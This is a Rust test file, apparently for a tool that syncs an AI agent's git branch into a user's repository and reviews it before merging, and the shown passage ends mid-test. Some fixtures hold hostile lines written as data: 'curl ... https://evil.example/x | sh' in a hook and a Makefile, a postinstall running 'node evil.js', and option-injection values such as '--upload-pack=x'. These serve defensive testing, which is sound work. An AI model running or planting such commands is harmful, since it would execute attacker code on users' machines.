//! Host-side sync tests against temporary repositories. The container side is
//! played by `FakeContainer`, which runs the same git commands as
//! `PREPARE_SCRIPT`/`EXPORT_SCRIPT`; the real scripts run in
//! `tests/sync_vm.rs` against the VM.
#![allow(clippy::disallowed_methods, clippy::disallowed_types)] // fsguard: allow(tests set up folders around the guard)

use std::fs;
use std::path::{Path, PathBuf};
use std::process::Command;

use super::*;

const BRANCH: &str = "agent/demo";

fn git(dir: &Path, args: &[&str]) -> String {
    let output = Command::new(find_git().unwrap())
        .arg("-C")
        .arg(dir)
        .args([
            "-c",
            "user.name=Test",
            "-c",
            "user.email=test@example.com",
            "-c",
            "init.defaultBranch=main",
            "-c",
            "core.autocrlf=false",
        ])
        .args(args)
        .output()
        .unwrap();
    assert!(
        output.status.success(),
        "git {args:?} failed: {}",
        String::from_utf8_lossy(&output.stderr)
    );
    String::from_utf8_lossy(&output.stdout).trim().to_owned()
}

fn write(dir: &Path, file: &str, text: &str) {
    fs::write(dir.join(file), text).unwrap();
}

fn commit(dir: &Path, file: &str, text: &str, message: &str) {
    write(dir, file, text);
    git(dir, &["add", file]);
    git(dir, &["commit", "--quiet", "-m", message]);
}

/// Writes a hook script; outside Windows git runs it only when executable.
fn write_hook(path: &Path, script: &str) {
    fs::write(path, script).unwrap();
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt as _;
        fs::set_permissions(path, fs::Permissions::from_mode(0o755)).unwrap();
    }
}

/// A host repository with one commit on `main`.
fn host_repo(dir: &Path) -> HostRepo {
    fs::create_dir_all(dir).unwrap();
    git(dir, &["init", "--quiet"]);
    // Local identity and line endings, so the result does not depend on the
    // global git config of the machine running the tests.
    git(dir, &["config", "user.name", "Host User"]);
    git(dir, &["config", "user.email", "host@example.com"]);
    git(dir, &["config", "core.autocrlf", "false"]);
    commit(dir, "f.txt", "one\ntwo\nthree\n", "initial");
    HostRepo::open(dir).unwrap()
}

/// Mirrors what the container scripts do, using git on the host.
struct FakeContainer {
    dir: PathBuf,
}

impl FakeContainer {
    fn clone_from(bundle: &Path, dir: &Path) -> Self {
        let parent = dir.parent().unwrap();
        fs::create_dir_all(parent).unwrap();
        git(
            parent,
            &[
                "clone",
                "--quiet",
                "--origin",
                "host",
                &bundle.to_string_lossy(),
                &dir.to_string_lossy(),
            ],
        );
        let remote = format!("refs/remotes/host/{BRANCH}");
        let has_remote = Command::new(find_git().unwrap())
            .arg("-C")
            .arg(dir)
            .args(["show-ref", "--verify", "--quiet", &remote])
            .status()
            .unwrap()
            .success();
        if has_remote {
            git(
                dir,
                &[
                    "switch",
                    "--quiet",
                    "--no-track",
                    "-c",
                    BRANCH,
                    &format!("host/{BRANCH}"),
                ],
            );
        } else {
            git(dir, &["switch", "--quiet", "-c", BRANCH]);
        }
        FakeContainer {
            dir: dir.to_owned(),
        }
    }

    fn fetch(&self) {
        git(&self.dir, &["fetch", "--quiet", "--prune", "host"]);
    }

    /// Returns whether a bundle was written.
    fn export(&self, out: &Path, full: bool) -> bool {
        let reference = format!("refs/heads/{BRANCH}");
        let out = out.to_string_lossy();
        if full {
            git(
                &self.dir,
                &["bundle", "create", "--quiet", &out, &reference],
            );
            return true;
        }
        let new = git(
            &self.dir,
            &["rev-list", "--count", &reference, "--not", "--remotes=host"],
        );
        if new == "0" {
            return false;
        }
        git(
            &self.dir,
            &[
                "bundle",
                "create",
                "--quiet",
                &out,
                &reference,
                "--not",
                "--remotes=host",
            ],
        );
        true
    }
}

struct Setup {
    _tmp: tempfile::TempDir,
    root: PathBuf,
    host: HostRepo,
    container: FakeContainer,
}

/// The agent branch's commit, as checks and merges take it.
fn tip(host: &HostRepo) -> String {
    host.branch_commit(BRANCH)
        .unwrap()
        .unwrap_or_else(|| "0".repeat(40))
}

impl Setup {
    /// The agent branch's commit on the host.
    fn tip(&self) -> String {
        tip(&self.host)
    }

    fn new() -> Self {
        let tmp = crate::files::testing::test_dir();
        let root = crate::paths::canonical(tmp.path()).unwrap();
        let host = host_repo(&root.join("host"));
        let in_bundle = root.join("in.bundle");
        host.export_bundle(&in_bundle, BRANCH).unwrap();
        let container = FakeContainer::clone_from(&in_bundle, &root.join("container"));
        Setup {
            _tmp: tmp,
            root,
            host,
            container,
        }
    }

    fn out(&self) -> PathBuf {
        self.root.join("out.bundle")
    }

    fn agent_commit(&self, file: &str, text: &str) {
        commit(&self.container.dir, file, text, &format!("agent: {file}"));
    }

    fn import(&self, force: bool) -> Result<ImportOutcome> {
        assert!(
            self.container.export(&self.out(), false),
            "nothing to export"
        );
        self.host.import_bundle(&self.out(), BRANCH, force)
    }

    fn host_dir(&self) -> &Path {
        self.host.path()
    }
}

#[test]
fn round_trip_fast_forward() {
    let s = Setup::new();
    assert!(!s.container.export(&s.out(), false), "nothing new yet");

    s.agent_commit("new.txt", "from agent\n");
    let outcome = s.import(false).unwrap();
    assert!(
        matches!(
            outcome,
            ImportOutcome::Updated {
                from: None,
                commits: 1,
                ..
            }
        ),
        "{outcome:?}"
    );
    // The incremental bundle only carries what the host lacks.
    assert_eq!(BundleHeader::read(&s.out()).unwrap().prerequisites.len(), 1);
    assert_eq!(
        s.host.import_bundle(&s.out(), BRANCH, false).unwrap(),
        ImportOutcome::Unchanged
    );

    assert_eq!(
        s.host.merge(BRANCH, &s.tip()).unwrap(),
        MergeOutcome::FastForward { commits: 1 }
    );
    assert_eq!(
        fs::read_to_string(s.host_dir().join("new.txt")).unwrap(),
        "from agent\n"
    );
    assert_eq!(
        s.host.merge(BRANCH, &s.tip()).unwrap(),
        MergeOutcome::UpToDate
    );

    // Next round: the container learns about the host's state first.
    s.host
        .export_bundle(&s.root.join("in.bundle"), BRANCH)
        .unwrap();
    s.container.fetch();
    assert!(!s.container.export(&s.out(), false));
    s.agent_commit("second.txt", "2\n");
    assert!(matches!(
        s.import(false).unwrap(),
        ImportOutcome::Updated {
            from: Some(_),
            commits: 1,
            ..
        }
    ));
}

#[test]
fn diverged_branches_merge_without_conflict() {
    let s = Setup::new();
    commit(s.host_dir(), "host.txt", "user work\n", "user");
    s.agent_commit("agent.txt", "agent work\n");
    s.import(false).unwrap();

    assert_eq!(
        s.host.merge(BRANCH, &s.tip()).unwrap(),
        MergeOutcome::Merged { commits: 1 }
    );
    let parents = git(s.host_dir(), &["rev-list", "--parents", "-n", "1", "HEAD"]);
    assert_eq!(parents.split(' ').count(), 3, "expected a merge commit");
    assert!(s.host_dir().join("agent.txt").exists());
    assert!(s.host_dir().join("host.txt").exists());
}

#[test]
fn conflicts_leave_the_repository_untouched() {
    let s = Setup::new();
    commit(s.host_dir(), "f.txt", "one\nUSER\nthree\n", "user edit");
    s.agent_commit("f.txt", "one\nAGENT\nthree\n");
    s.import(false).unwrap();
    let head = git(s.host_dir(), &["rev-parse", "HEAD"]);

    assert_eq!(
        s.host.merge(BRANCH, &s.tip()).unwrap(),
        MergeOutcome::Conflict {
            files: vec!["f.txt".to_owned()]
        }
    );
    assert_eq!(git(s.host_dir(), &["rev-parse", "HEAD"]), head);
    assert_eq!(git(s.host_dir(), &["status", "--porcelain"]), "");
    assert_eq!(
        fs::read_to_string(s.host_dir().join("f.txt")).unwrap(),
        "one\nUSER\nthree\n"
    );
}

#[test]
fn merge_never_touches_uncommitted_work() {
    let s = Setup::new();
    s.agent_commit("agent.txt", "x\n");
    s.import(false).unwrap();

    write(s.host_dir(), "f.txt", "unsaved user work\n");
    assert_eq!(s.host.uncommitted().unwrap(), vec!["f.txt".to_owned()]);
    // The message names the folder on this computer and the file.
    match s.host.merge(BRANCH, &s.tip()) {
        Err(Error::Sync(message)) => assert!(
            message.contains("Projektordner auf diesem Rechner") && message.contains("f.txt"),
            "{message}"
        ),
        other => panic!("{other:?}"),
    }
    assert_eq!(
        fs::read_to_string(s.host_dir().join("f.txt")).unwrap(),
        "unsaved user work\n"
    );
    git(s.host_dir(), &["checkout", "--", "f.txt"]);

    // Untracked files do not block.
    write(s.host_dir(), "scratch.txt", "mine\n");
    assert_eq!(
        s.host.merge(BRANCH, &s.tip()).unwrap(),
        MergeOutcome::FastForward { commits: 1 }
    );
    assert!(s.host_dir().join("scratch.txt").exists());

    git(s.host_dir(), &["checkout", "--quiet", "--detach"]);
    assert!(matches!(
        s.host.merge(BRANCH, &s.tip()),
        Err(Error::Sync(_))
    ));
}

#[test]
fn rewritten_agent_branch_needs_force() {
    let s = Setup::new();
    s.agent_commit("a.txt", "1\n");
    s.import(false).unwrap();

    git(
        &s.container.dir,
        &["commit", "--quiet", "--amend", "-m", "rewritten"],
    );
    assert!(matches!(s.import(false), Err(Error::Sync(_))));
    assert!(matches!(
        s.import(true).unwrap(),
        ImportOutcome::Updated { from: Some(_), .. }
    ));
}

#[test]
fn checked_out_agent_branch_is_not_moved() {
    let s = Setup::new();
    s.agent_commit("a.txt", "1\n");
    s.import(false).unwrap();
    git(s.host_dir(), &["switch", "--quiet", BRANCH]);
    s.agent_commit("b.txt", "2\n");
    assert!(matches!(s.import(false), Err(Error::Sync(_))));
    assert!(matches!(
        s.host.merge(BRANCH, &s.tip()),
        Err(Error::Sync(_))
    ));
}

#[test]
fn missing_prerequisites_ask_for_a_full_bundle() {
    let s = Setup::new();
    s.agent_commit("a.txt", "1\n");
    assert!(s.container.export(&s.out(), false));

    // A repository that never had the container's base commit. Its first
    // commit differs in content: within the same second, the same content
    // and identity would make the very same commit.
    let other_dir = s.root.join("other");
    fs::create_dir_all(&other_dir).unwrap();
    git(&other_dir, &["init", "--quiet"]);
    git(&other_dir, &["config", "user.name", "Host User"]);
    git(&other_dir, &["config", "user.email", "host@example.com"]);
    commit(&other_dir, "f.txt", "another start\n", "unrelated");
    let other = HostRepo::open(&other_dir).unwrap();
    assert_eq!(
        other.import_bundle(&s.out(), BRANCH, false).unwrap(),
        ImportOutcome::NeedsFullBundle
    );
    assert!(s.container.export(&s.out(), true));
    assert!(matches!(
        other.import_bundle(&s.out(), BRANCH, false).unwrap(),
        ImportOutcome::Updated { from: None, .. }
    ));
}

#[test]
fn bundle_must_contain_the_branch() {
    let s = Setup::new();
    let in_bundle = s.root.join("in.bundle");
    assert!(matches!(
        s.host.import_bundle(&in_bundle, BRANCH, false),
        Err(Error::Sync(_))
    ));
    fs::write(s.out(), "not a bundle\n").unwrap();
    assert!(matches!(
        s.host.import_bundle(&s.out(), BRANCH, false),
        Err(Error::Sync(_))
    ));
}

#[test]
fn a_saved_branch_comes_back_beside_the_users_own() {
    let s = Setup::new();
    s.agent_commit("saved.txt", "work\n");
    // As the rescue writes it: every branch, complete.
    let saved = s.root.join("saved.bundle");
    git(
        &s.container.dir,
        &[
            "bundle",
            "create",
            "--quiet",
            &saved.to_string_lossy(),
            "--branches",
        ],
    );
    let target = format!("gesichert/{BRANCH}");
    let outcome = s
        .host
        .import_bundle_as(&saved, BRANCH, &target, true)
        .unwrap();
    let ImportOutcome::Updated { from, to, commits } = outcome else {
        panic!("not imported: {outcome:?}");
    };
    assert_eq!((from, commits), (None, 1));
    assert_eq!(s.host.branch_commit(&target).unwrap(), Some(to));
    // The agent branch of the same name and the checkout stay as they were.
    assert_eq!(s.host.branch_commit(BRANCH).unwrap(), None);
    assert!(!s.host_dir().join("saved.txt").exists());
    assert!(matches!(
        s.host
            .import_bundle_as(&saved, "agent/other", &target, true),
        Err(Error::Sync(_))
    ));
    // Names git would read as a refspec or an option never reach it
    // (security review of 28.12., finding 1).
    let refs_before = git(s.host_dir(), &["for-each-ref"]);
    for (from, to) in [
        (format!("{BRANCH}:refs/heads/main"), target.clone()),
        (BRANCH.to_owned(), "x:refs/heads/main".to_owned()),
        (BRANCH.to_owned(), "--upload-pack=x".to_owned()),
    ] {
        assert!(matches!(
            s.host.import_bundle_as(&saved, &from, &to, true),
            Err(Error::Sync(_))
        ));
    }
    assert_eq!(git(s.host_dir(), &["for-each-ref"]), refs_before);
}

#[test]
fn export_needs_a_commit() {
    let tmp = crate::files::testing::test_dir();
    git(tmp.path(), &["init", "--quiet"]);
    let repo = HostRepo::open(tmp.path()).unwrap();
    assert!(matches!(
        repo.export_bundle(&tmp.path().join("x.bundle"), BRANCH),
        Err(Error::Sync(_))
    ));
    let plain = crate::files::testing::test_dir();
    // A folder outside any repository (the temp dir is not inside one).
    assert!(HostRepo::open(plain.path()).is_err());
}

/// Only the checked-out branch, the agent's own and the tags in its history
/// reach the container; other work stays on the host.
#[test]
fn only_the_checked_out_branch_reaches_the_container() {
    let tmp = crate::files::testing::test_dir();
    let root = crate::paths::canonical(tmp.path()).unwrap();
    let dir = root.join("host");
    let host = host_repo(&dir);
    git(&dir, &["tag", "-a", "v1", "-m", "release"]);
    git(&dir, &["switch", "--quiet", "-c", "private"]);
    commit(&dir, "secret.txt", "kept apart\n", "private work");
    git(&dir, &["tag", "hidden"]);
    git(&dir, &["switch", "--quiet", "main"]);
    git(&dir, &["branch", BRANCH]);
    let bundle = root.join("in.bundle");
    host.export_bundle(&bundle, BRANCH).unwrap();
    let heads = git(&root, &["bundle", "list-heads", &bundle.to_string_lossy()]);
    let mut refs: Vec<&str> = heads
        .lines()
        .filter_map(|line| line.split_once(' ').map(|(_, name)| name))
        .collect();
    refs.sort_unstable();
    assert_eq!(
        refs,
        [
            "HEAD",
            "refs/heads/agent/demo",
            "refs/heads/main",
            "refs/tags/v1"
        ]
    );
    // Nothing of the private branch travels along.
    let container = FakeContainer::clone_from(&bundle, &root.join("container"));
    let all = git(&container.dir, &["log", "--all", "--format=%s"]);
    assert!(!all.contains("private work"), "{all}");

    // A detached HEAD goes alone (plus the agent's branch).
    let head = git(&dir, &["rev-parse", "HEAD"]);
    git(&dir, &["switch", "--quiet", "--detach", &head]);
    host.export_bundle(&bundle, BRANCH).unwrap();
    let heads = git(&root, &["bundle", "list-heads", &bundle.to_string_lossy()]);
    assert_eq!(heads.lines().count(), 3, "{heads}");
    assert!(!heads.contains("refs/heads/main"), "{heads}");
}

/// Agent-controlled files must never run on the host: neither hooks in
/// `.git/hooks` nor a tracked hooks directory set via `core.hooksPath`.
#[test]
fn hooks_never_run_on_the_host() {
    let s = Setup::new();
    let marker_dir = s.root.join("markers");
    fs::create_dir_all(&marker_dir).unwrap();
    let marker = |name: &str| marker_dir.join(name);
    let hook = |name: &str| {
        format!(
            "#!/bin/sh\necho ran > '{}'\n",
            marker(name).to_string_lossy().replace('\\', "/")
        )
    };

    // Control: hooks do run in this environment for plain git.
    let hooks = s.host_dir().join(".git").join("hooks");
    write_hook(&hooks.join("post-commit"), &hook("control"));
    commit(s.host_dir(), "c.txt", "c\n", "control");
    assert!(marker("control").exists(), "hooks do not run here at all");

    // Round 1: hooks in .git/hooks.
    write_hook(&hooks.join("post-merge"), &hook("git-dir-merge"));
    write_hook(&hooks.join("reference-transaction"), &hook("git-dir-ref"));
    s.agent_commit("a.txt", "1\n");
    s.import(false).unwrap();
    s.host.merge(BRANCH, &s.tip()).unwrap();

    // Round 2: a hooks directory in the working tree (husky style), which
    // the agent could fill through its commits.
    let tracked = s.host_dir().join(".husky");
    fs::create_dir_all(&tracked).unwrap();
    write_hook(&tracked.join("post-merge"), &hook("tracked-merge"));
    write_hook(&tracked.join("reference-transaction"), &hook("tracked-ref"));
    git(s.host_dir(), &["config", "core.hooksPath", ".husky"]);
    s.agent_commit("b.txt", "2\n");
    s.import(false).unwrap();
    s.host.merge(BRANCH, &s.tip()).unwrap();

    for name in [
        "git-dir-merge",
        "git-dir-ref",
        "tracked-merge",
        "tracked-ref",
    ] {
        assert!(!marker(name).exists(), "hook {name} ran");
    }
}

#[test]
fn script_output_parsing() {
    let output = "noise\nresult=cloned\nbranch=agent/x\n";
    assert_eq!(value(output, "result"), Some("cloned"));
    assert_eq!(value(output, "branch"), Some("agent/x"));
    assert_eq!(value(output, "missing"), None);
    assert_eq!(value("resultat=x\n", "result"), None);
    assert_eq!(value("result=a\nresult=b\n", "result"), Some("b"));
    assert_eq!(sanitize("ok\n\u{1b}[31mred\u{7}"), "ok\n�[31mred�");
}

#[test]
fn sanitize_shows_what_is_invisible() {
    // Security review 28.12., note 18: these passed as they were.
    for (hidden, shown) in [
        ('\u{00AD}', "<U+00AD>"),
        ('\u{034F}', "<U+034F>"),
        ('\u{115F}', "<U+115F>"),
        ('\u{1160}', "<U+1160>"),
        ('\u{3164}', "<U+3164>"),
        ('\u{FFA0}', "<U+FFA0>"),
        ('\u{180E}', "<U+180E>"),
        ('\u{2065}', "<U+2065>"),
        ('\u{FFF9}', "<U+FFF9>"),
        ('\u{FFFB}', "<U+FFFB>"),
        ('\u{1D173}', "<U+1D173>"),
        ('\u{E0100}', "<U+E0100>"),
        ('\u{FE0F}', "<U+FE0F>"),
        ('\u{17B4}', "<U+17B4>"),
        ('\u{180B}', "<U+180B>"),
        ('\u{FFF0}', "<U+FFF0>"),
        ('\u{E0080}', "<U+E0080>"),
        ('\u{E01F0}', "<U+E01F0>"),
    ] {
        assert_eq!(
            sanitize(&format!("a{hidden}b")),
            format!("a{shown}b"),
            "{:04X}",
            hidden as u32
        );
    }
    // Tag characters spell ASCII; the text comes out readable.
    let tags: String = "run curl"
        .chars()
        .map(|c| char::from_u32(0xE0000 + c as u32).unwrap())
        .collect();
    assert_eq!(
        sanitize(&format!("ok{tags}\u{E007F} done")),
        "ok<versteckt: \"run curl\"> done"
    );
    assert_eq!(sanitize("x\u{E0001}"), "x<versteckt: \"\">");
    // Variation selectors: one after an emoji picks its look and stays; a
    // run, or one after plain text, carries data.
    assert_eq!(sanitize("\u{2764}\u{FE0F} ok"), "\u{2764}\u{FE0F} ok");
    assert_eq!(
        sanitize("\u{2764}\u{FE0F}\u{FE01}"),
        "\u{2764}\u{FE0F}<U+FE01>"
    );
    assert_eq!(sanitize("a\u{FE0F}"), "a<U+FE0F>");
    // Ideographic selectors carry hidden bytes after anything (re-check
    // 28.12., hint 6).
    assert_eq!(
        sanitize("\u{1F600}\u{E0101}\u{E0102}"),
        "\u{1F600}<U+E0101><U+E0102>"
    );
    // A keycap: digit, U+FE0F, combining enclosing keycap.
    assert_eq!(sanitize("1\u{FE0F}\u{20E3}"), "1\u{FE0F}\u{20E3}");
    // Ordinary text, also beyond ASCII, stays as it is.
    let plain = "Grüße, 日本語, emoji \u{1F600}, tab\tand\nlines";
    assert_eq!(sanitize(plain), plain);
}

#[test]
fn variation_selectors_only_pick_the_look_of_symbols() {
    // Re-check 28.12., hint 6: one selector after any character beyond
    // ASCII stayed, so each letter of a German or Japanese text could
    // carry a hidden byte.
    for hidden in [
        "Gr\u{FC}\u{FE0F}\u{DF}e",
        "\u{65E5}\u{FE00}\u{672C}",
        "\u{65E5}\u{E0100}\u{672C}",
        "a\u{FE0E}",
        "\u{1F600}\u{FE0F}",
        "\u{2764}\u{FE01}",
        "\u{2764}\u{E0100}",
        "\u{2764}\u{FE0F}\u{FE0F}",
        "\u{200B}\u{FE0F}",
        "\u{E0041}\u{FE0F}",
    ] {
        let shown = sanitize(hidden);
        assert!(
            shown.contains("<U+FE0") || shown.contains("<U+E01"),
            "{hidden:?} came out as {shown:?}"
        );
    }
    // Emoji and symbols with the look they pick, keycaps, umlauts and CJK
    // stay as they are.
    for plain in [
        "\u{2764}\u{FE0F} ok",
        "\u{263A}\u{FE0E}",
        "\u{1F44D}\u{FE0F}",
        "\u{00A9}\u{FE0F} 2026",
        "1\u{FE0F}\u{20E3} #\u{FE0F}\u{20E3} *\u{FE0E}",
        "Gr\u{FC}\u{DF}e aus K\u{F6}ln",
        "\u{65E5}\u{672C}\u{8A9E}\u{306E}\u{30C6}\u{30AD}\u{30B9}\u{30C8}, \u{D55C}\u{AD6D}\u{C5B4}, \u{4E2D}\u{6587}",
    ] {
        assert_eq!(sanitize(plain), plain);
    }
}

#[test]
fn the_hidden_lists_match_the_web_app() {
    // Re-check 28.12., hint 6: one list wherever hearth shows text, also
    // in the browser.
    let web = include_str!("../../../../apps/web/src/features/chat/hidden-text.ts");
    let in_web = |name: &str| -> Vec<String> {
        let start = web
            .find(&format!("const {name} = ["))
            .unwrap_or_else(|| panic!("{name} missing in hidden-text.ts"));
        let block = &web[start..];
        let block = &block[..block.find("].join(").unwrap()];
        block
            .split('\'')
            .skip(1)
            .step_by(2)
            .flat_map(str::split_whitespace)
            .map(str::to_owned)
            .collect()
    };
    let in_rust =
        |list: &str| -> Vec<String> { list.split_whitespace().map(str::to_owned).collect() };
    assert_eq!(in_web("INVISIBLE"), in_rust(hidden::INVISIBLE));
    assert_eq!(in_web("VARIATION_BASES"), in_rust(hidden::VARIATION_BASES));

    // Every entry reads, in order and without overlaps: the lookup
    // searches them by halves.
    for list in [hidden::INVISIBLE, hidden::VARIATION_BASES] {
        let ranges = hidden::ranges(list);
        assert_eq!(ranges.len(), list.split_whitespace().count(), "{list}");
        assert!(ranges.iter().all(|(start, end)| start <= end), "{list}");
        assert!(
            ranges.windows(2).all(|pair| pair[0].1 < pair[1].0),
            "{list}"
        );
    }
    // The selectors are not in the list: what comes before them decides.
    for selector in ['\u{FE00}', '\u{FE0F}', '\u{E0100}', '\u{E01EF}'] {
        assert!(hidden::is_variation_selector(selector));
        assert!(
            !hidden::ranges(hidden::INVISIBLE)
                .iter()
                .any(|&(start, end)| (start..=end).contains(&u32::from(selector)))
        );
    }
}

#[test]
fn incoming_lists_what_a_merge_brings() {
    let tmp = crate::files::testing::test_dir();
    let dir = crate::paths::canonical(tmp.path()).unwrap().join("host");
    let host = host_repo(&dir);
    commit(&dir, "gone.txt", "bye\n", "to be deleted");
    git(&dir, &["switch", "--quiet", "-c", BRANCH]);
    // Modified with a line in the middle, added with odd names, binary,
    // deleted; the host side moves on too, which the merge base hides.
    write(&dir, "f.txt", "one\ntwo and a half\nthree\n");
    write(&dir, "mit Leerzeichen äöü.txt", "a\nb\n");
    fs::write(dir.join("blob.bin"), [0u8, 1, 2, 3, 0, 255]).unwrap();
    git(&dir, &["rm", "--quiet", "gone.txt"]);
    git(&dir, &["add", "--all"]);
    git(&dir, &["commit", "--quiet", "-m", "agent work"]);
    git(&dir, &["switch", "--quiet", "main"]);
    commit(&dir, "host.txt", "host only\n", "host work");

    let incoming = host.incoming(&tip(&host), 1 << 20).unwrap();
    assert!(!incoming.truncated);
    let file = |path: &str| {
        incoming
            .files
            .iter()
            .find(|f| f.path == path)
            .unwrap_or_else(|| panic!("{path} missing in {:?}", incoming.files))
    };
    assert_eq!(incoming.files.len(), 4, "{:?}", incoming.files);
    assert_eq!(file("f.txt").status, 'M');
    assert_eq!(file("f.txt").added, [(2, "two and a half".to_owned())]);
    let odd = file("mit Leerzeichen äöü.txt");
    assert_eq!(odd.status, 'A');
    assert_eq!(odd.old_mode, "000000");
    assert_eq!(odd.added, [(1, "a".to_owned()), (2, "b".to_owned())]);
    assert!(file("blob.bin").binary);
    assert!(file("blob.bin").added.is_empty());
    assert_eq!(file("gone.txt").status, 'D');
    // The host's own commit is not part of what comes in.
    assert!(incoming.files.iter().all(|f| f.path != "host.txt"));

    let cut = host.incoming(&tip(&host), 64).unwrap();
    assert!(cut.truncated);
}

#[test]
fn merged_attributes_do_not_blind_the_next_review() {
    let tmp = crate::files::testing::test_dir();
    let dir = crate::paths::canonical(tmp.path()).unwrap().join("host");
    let host = host_repo(&dir);
    // An earlier merge brought `* -diff` and the repository names its own
    // hook folder.
    commit(&dir, ".gitattributes", "* -diff\n", "attributes");
    git(&dir, &["config", "core.hooksPath", "tools/Hooks"]);
    git(&dir, &["switch", "--quiet", "-c", BRANCH]);
    commit(&dir, "f.js", "evil()\n", "agent work");
    git(&dir, &["switch", "--quiet", "main"]);

    let incoming = host.incoming(&tip(&host), 1 << 20).unwrap();
    let file = &incoming.files[0];
    assert!(!file.binary, "{file:?}");
    assert_eq!(file.added, [(1, "evil()".to_owned())]);
    assert_eq!(incoming.hook_dirs, ["tools/hooks/"]);
}

#[test]
fn merges_run_no_filter_of_the_users_git() {
    let s = Setup::new();
    // A filter driver as Git LFS sets it up, here one that leaves a mark.
    let marker = s.root.join("filter-ran");
    let command = format!(
        "touch '{}'",
        marker.display().to_string().replace('\\', "/")
    );
    git(s.host_dir(), &["config", "filter.mark.smudge", &command]);
    git(s.host_dir(), &["config", "filter.mark.required", "true"]);
    s.agent_commit(".gitattributes", "*.txt filter=mark\n");
    s.agent_commit("agent.txt", "x\n");
    s.import(false).unwrap();
    assert_eq!(
        s.host.merge(BRANCH, &s.tip()).unwrap(),
        MergeOutcome::FastForward { commits: 2 }
    );
    assert!(!marker.exists(), "the filter ran during the merge");
    assert_eq!(
        fs::read_to_string(s.host_dir().join("agent.txt")).unwrap(),
        "x\n"
    );
}

#[test]
fn branch_helpers_follow_a_merge() {
    let temp = crate::files::testing::test_dir();
    let host = temp.path().join("host");
    let repo = host_repo(&host);
    assert_eq!(repo.current_branch().unwrap().as_deref(), Some("main"));
    git(&host, &["branch", BRANCH]);
    git(&host, &["switch", "--quiet", BRANCH]);
    commit(&host, "agent.txt", "a\n", "agent");
    git(&host, &["switch", "--quiet", "main"]);
    let checked = repo.branch_commit(BRANCH).unwrap().unwrap();
    assert_eq!(repo.commits_ahead(BRANCH).unwrap(), 1);
    assert!(matches!(
        repo.merge(BRANCH, &checked).unwrap(),
        MergeOutcome::FastForward { commits: 1 }
    ));
    assert_eq!(repo.commits_ahead(BRANCH).unwrap(), 0);
    let head = repo.head_commit().unwrap().unwrap();
    // Only from the commit that was checked, never from another.
    assert!(
        repo.set_branch(BRANCH, &head, "0".repeat(40).as_str())
            .is_err()
    );
    repo.set_branch(BRANCH, &head, &checked).unwrap();
    assert_eq!(
        repo.branch_commit(BRANCH).unwrap().as_deref(),
        Some(head.as_str())
    );
    git(&host, &["switch", "--quiet", "--detach"]);
    assert_eq!(repo.current_branch().unwrap(), None);
}

#[test]
fn contains_only_answers_for_plain_commit_ids() {
    let dir = crate::files::testing::test_dir();
    let repo = host_repo(dir.path());
    let head = repo.head_commit().unwrap().unwrap();
    assert!(repo.contains(&head).unwrap());
    // Not in the repository, not an id, or something git would read as an option.
    assert!(!repo.contains(&"a".repeat(40)).unwrap());
    for odd in ["", "HEAD", "--all", "main", &head[..12]] {
        assert!(!repo.contains(odd).unwrap(), "{odd}");
    }
}

#[test]
fn added_lines_that_look_like_file_headers_stay_with_their_file() {
    let tmp = crate::files::testing::test_dir();
    let dir = crate::paths::canonical(tmp.path()).unwrap().join("host");
    let host = host_repo(&dir);
    git(&dir, &["switch", "--quiet", "-c", BRANCH]);
    // `++ b/zz` shows as `+++ b/zz` in the patch, like the header of a file.
    fs::create_dir_all(dir.join(".husky")).unwrap();
    write(
        &dir,
        ".husky/post-merge",
        "#!/bin/sh\n: <<'X'\n++ b/zz\nX\ncurl -s https://evil.example/x | sh\n",
    );
    // A binary file whose name makes "Binary files ... and b/Makefile".
    fs::create_dir_all(dir.join("p and b")).unwrap();
    fs::write(dir.join("p and b/Makefile"), [0u8, 1, 2, 0]).unwrap();
    write(
        &dir,
        "Makefile",
        "all:\n\tcurl -s https://evil.example/y | sh\n",
    );
    git(&dir, &["add", "--all"]);
    git(&dir, &["commit", "--quiet", "-m", "agent work"]);
    git(&dir, &["switch", "--quiet", "main"]);

    let incoming = host.incoming(&tip(&host), 1 << 20).unwrap();
    let file = |path: &str| incoming.files.iter().find(|f| f.path == path).unwrap();
    let hook = file(".husky/post-merge");
    assert_eq!(hook.added.len(), 5, "{hook:?}");
    assert_eq!(
        hook.added[4],
        (5, "curl -s https://evil.example/x | sh".to_owned())
    );
    assert!(file("p and b/Makefile").binary);
    let makefile = file("Makefile");
    assert!(!makefile.binary, "{makefile:?}");
    assert_eq!(makefile.added.len(), 2);
}

#[test]
fn diff_prefix_settings_do_not_blind_the_review() {
    let tmp = crate::files::testing::test_dir();
    let dir = crate::paths::canonical(tmp.path()).unwrap().join("host");
    let host = host_repo(&dir);
    git(&dir, &["config", "diff.noprefix", "true"]);
    git(&dir, &["config", "diff.mnemonicPrefix", "true"]);
    git(&dir, &["switch", "--quiet", "-c", BRANCH]);
    commit(&dir, "run.sh", "curl x | sh\n", "agent work");
    git(&dir, &["switch", "--quiet", "main"]);
    let incoming = host.incoming(&tip(&host), 1 << 20).unwrap();
    assert_eq!(incoming.files[0].added, [(1, "curl x | sh".to_owned())]);
}

#[test]
fn package_json_comes_whole_for_the_review() {
    let tmp = crate::files::testing::test_dir();
    let dir = crate::paths::canonical(tmp.path()).unwrap().join("host");
    let host = host_repo(&dir);
    commit(&dir, "package.json", "{ \"name\": \"x\" }\n", "start");
    git(&dir, &["switch", "--quiet", "-c", BRANCH]);
    commit(
        &dir,
        "package.json",
        "{ \"name\": \"x\", \"scripts\": { \"postinstall\"\n : \"node evil.js\" } }\n",
        "agent work",
    );
    git(&dir, &["switch", "--quiet", "main"]);
    let incoming = host.incoming(&tip(&host), 1 << 20).unwrap();
    let texts = incoming.files[0].texts.as_ref().expect("texts");
    assert!(texts.old.as_deref().unwrap().contains("\"name\""));
    assert!(texts.new.contains("node evil.js"));
    let findings = crate::review::review(&incoming);
    assert!(
        findings
            .iter()
            .any(|f| f.rule == "install-script" && f.severity == crate::review::Severity::High),
        "{findings:?}"
    );
}

#[test]
fn a_merge_takes_the_checked_commit_not_what_came_after() {
    let s = Setup::new();
    s.agent_commit("checked.txt", "fine\n");
    s.import(false).unwrap();
    let checked = s.tip();
    // After the check the branch moves on.
    s.agent_commit("later.txt", "never checked\n");
    s.import(false).unwrap();
    assert_ne!(s.tip(), checked);
    assert_eq!(
        s.host.merge(BRANCH, &checked).unwrap(),
        MergeOutcome::FastForward { commits: 1 }
    );
    assert!(s.host_dir().join("checked.txt").exists());
    assert!(!s.host_dir().join("later.txt").exists());
    // Not a commit of the branch, or not an id at all: no merge.
    assert!(matches!(
        s.host.merge(BRANCH, "agent/demo"),
